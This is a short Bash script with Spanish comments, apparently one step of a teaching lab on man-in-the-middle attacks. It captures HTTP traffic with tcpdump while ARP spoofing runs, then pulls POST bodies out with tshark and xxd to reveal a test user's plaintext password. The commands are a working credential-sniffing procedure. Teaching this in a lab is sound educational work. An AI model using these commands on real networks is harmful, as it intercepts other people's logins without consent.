#!/usr/bin/env bash
# =============================================================================
# 05 - Capturar y leer las credenciales en claro
# MAQUINA : parrot
# ORDEN   : con 01-arpspoof.sh corriendo en otra terminal
# RESULT  : username=vboxuser&password=ClaveDePrueba123
# =============================================================================
set -uo pipefail
export PATH="$PATH:/usr/sbin:/sbin"

# tcpdump en segundo plano con timeout: captura mientras "generar-trafico.sh"
# corre en la victima. -s0 captura el paquete completo (si no, se corta el body).
sudo timeout 25 tcpdump -i enp0s8 -s0 -w /home/user/lab/mitm-http.pcap "tcp port 80" >/dev/null 2>&1 &
sleep 2
echo "Capturando 25 s. Ejecuta ahora 03-generar-trafico.sh en la victima."
sleep 26

echo "=== cuerpo del POST en crudo: tshark lo entrega en HEXADECIMAL ==="
sudo tshark -r /home/user/lab/mitm-http.pcap -Y "http.request.method==POST" \
    -T fields -e http.host -e http.request.uri -e http.file_data

echo "=== el mismo body decodificado con xxd -r -p ==="
sudo tshark -r /home/user/lab/mitm-http.pcap -Y "http.request.method==POST" \
    -T fields -e http.file_data | xxd -r -p
echo
